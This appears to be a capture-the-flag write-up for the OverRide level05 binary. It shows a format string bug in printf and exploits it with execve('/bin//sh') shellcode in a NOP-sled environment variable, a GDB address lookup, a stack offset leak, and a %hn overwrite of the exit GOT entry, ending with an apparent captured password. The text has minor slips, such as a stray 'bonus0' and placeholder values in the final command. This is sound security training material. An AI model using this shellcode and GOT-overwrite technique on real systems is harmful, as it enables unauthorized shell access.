# Program behavior

The binary promts for user input. The input itself is printed again with changing capital letters to lower ones. All other characters stay the same. Afterwards the program terminates.

```bash
level05@OverRide:~$ ./level05 
Test #provided user input
test
level05@OverRide:~$
```

# Static analysis 

## Ghidra

After decompiling the binary with Ghidra we see that we can focus on main as only function.

**main**
```C
oid main(void)

{
   byte bVar1;
   uint uVar2;
   byte *pbVar3;
   byte bVar4;
   byte local_78 [100];
   uint local_14;
   
   bVar4 = 0;
   local_14 = 0;
   fgets((char *)local_78,100,stdin);
   local_14 = 0;
   do {
      uVar2 = 0xffffffff;
      pbVar3 = local_78;
      do {
          if (uVar2 == 0) break;
          uVar2 = uVar2 - 1;
          bVar1 = *pbVar3;
          pbVar3 = pbVar3 + (uint)bVar4 * -2 + 1;
      } while (bVar1 != 0);
      if (~uVar2 - 1 <= local_14) {
          printf((char *)local_78);
                                 /* WARNING: Subroutine does not return */
          exit(0);
      }
      if (('@' < (char)local_78[local_14]) && ((char)local_78[local_14] < '[')) {
          local_78[local_14] = local_78[local_14] ^ 0x20;
      }
      local_14 = local_14 + 1;
   } while( true );
}
```

As already seen in the program behaviour analysis the main() checks the user input. user input is written into local_78 (up to 100 bytes, which matches variable length) and capital letters are convertd to lower case ones. All other characters stay the same. Each character is then printed by a printf() that leaves the user define the formating. Afterwards the program exits with 0.

The important observations are:

* user input is stored in local_78
* Upper case characters are transformed to lower case
* There is no /bin/sh or ececve() in place in the binary
* A printf() with user defined formating is used
* After the printf() an exit() follows directly and can be used to be overwritten with address of injected shellcode


## objdump


```bash
level05@OverRide:~$ objdump -R level05 

level05:     file format elf32-i386

DYNAMIC RELOCATION RECORDS
OFFSET   TYPE              VALUE 
080497c4 R_386_GLOB_DAT    __gmon_start__
080497f0 R_386_COPY        stdin
080497d4 R_386_JUMP_SLOT   printf
080497d8 R_386_JUMP_SLOT   fgets
080497dc R_386_JUMP_SLOT   __gmon_start__
080497e0 R_386_JUMP_SLOT   exit
080497e4 R_386_JUMP_SLOT   __libc_start_main
```

The exit() function is located at '0x080497e0'.

# Vulnerability identification

The `level5` binary contains a format string vulnerability caused by passing user input directly into `printf`.

Because the format string is fully user-controlled, it is possible to:

- leak stack memory to determine argument layout
- identify the correct stack offset for controlled input
- perform arbitrary memory writes using `%n` / `%hn`

The vulnerability is caused by an unsafe call to `printf` where the user input is interpreted as the format string:

```c
printf(buffer);
```

Instead of a secure implementation such as:

```c
printf("%s", buffer);
```

This allows attacker-controlled format specifiers to be executed by the program, including:

- `%x` → leak stack values and memory contents
- `%p` → leak pointer addresses
- `%n` / `%hn` → write the number of printed characters into memory

## Place Shellcode in the Environment variables

By trying to inject the shellcode into the variable local_78 directly and executing it, nothing happens this is probably due to security measures in regards of stack execution. But the shellcode can be placed in an environmental variable instead.

```bash
export PAYLOAD=$(python -c 'print "\x90"*100000 +"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"')
```

### Payload Explanation:
The section following the NOP sled is a standard, null-byte-free 32-bit x86 shellcode designed to execute a system shell. It operates by setting up the CPU registers to invoke the execve system call `(syscall number 11). First, it clears the EAX register using an XOR operation `(xor eax, eax)` to create a zero without using literal null bytes (\x00), which would prematurely terminate string functions like `strcpy`. It pushes this zero onto the stack to act as a string terminator, followed by the string "//sh" and "/bin" in reverse order. It then points the EBX register to the top of the stack, establishing the first argument: the path "/bin//sh". Next, it builds an array of pointers on the stack for the execution arguments and points ECX to it. Finally, it loads the value 0xb (11) into EAX and triggers a kernel interrupt (int 0x80), instructing the operating system to execute `execve("/bin//sh", ["/bin//sh", NULL], NULL)` and hand over an interactive command prompt.


### Result:
We obtain a memory address pointing directly into our massive `NOP` sled . Because the `NOP` sled is huge, the exact address doesn't need to be perfectly precise, just close enough to land inside the sled.

---

## Locating the approximate Environment Payloade Address in GDB

The shellcode address is found by examining the process environment and stack mapping within the debugger to locate where our PAYLOAD variable resides.

```bash
gdb ./bonus0
(gdb) start
(gdb) show environment PAYLOAD // check
(gdb) print (char *)getenv("PAYLOAD")
```

### Action:
1. Start the binary within GDB using `start so the process environment space is completely initialized in memory.
2. Verify the variable is successfully exported and loaded into the process workspace by running `show environment PAYLOAD`.
3. Execute `print (char *)getenv("PAYLOAD")`. This instructs GDB to call the runtime environment lookup function and cast the resulting pointer to a character string.

### Result:
Exanple (changes between executions):
```bash
(gdb) print (char *)getenv("PAYLOAD")
$1 = 0xfffe5902  "\220\220\220\220\220..."
```
will use <ENV_PAYLOAD_ADDR> in latter steps to show build steps

GDB will print the precise memory address <ENV_PAYLOAD_ADDR> followed by the contents of your variable. Because our payload contains a massive NOP sled, you can use this address directly, or add a slight offset to it (e.g., adding 1000 bytes to the address) to ensure execution lands safely in the middle of the 0x90 sequence. This address will replace the macro in the final execution string.

## Used printf() memory

```bash
level05@OverRide:~$ ./level05 
AAAA 0 %x 1 %x 2 %x 3 %x 4 %x 5 %x 6 %x 7 %x 8 %x 9 %x 10 %x 11 %x 12 %x
aaaa 0 64 1 f7fcfac0 2 f7ec3add 3 ffffd6df 4 ffffd6de 5 0 6 ffffffff 7 ffffd764 8 f7fdb000 9 61616161 10 25203020 11 20312078 12 32207825
```
The small 'a' is at the tenth position (index 9). As our address is splitted due to it's length we use the 10th and 11th position in our payload.


# Payload explanation

```bash
export PAYLOAD=$(python -c 'print "\x90"*100000 +"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"')
```

```gdb
gdb ./level05
(gdb) start
(gdb) print (char *)getenv("PAYLOAD")
$1 = 0xfffe5902 "\220\220\220\220\220..."
```

Calculation logic:
PAYLOAD address in gdb: 0xfffe5902 
XXX = dec(5902) - 8 = 22786 - 8 = 22778 
YYY = dec(fffe) - dec(5902) = 65534 - 22786= 42748  


```bash
(python -c 'import sys; sys.stdout.write("\xe0\x97\x04\x08\xe2\x97\x04\x08%XXXc%10$hn%YYYc%11$hn")'; cat) | ./level05
```

```
h4GtNnaMs2kZFN92ymTr2DcJHAzMfzLW25Ep59mq
```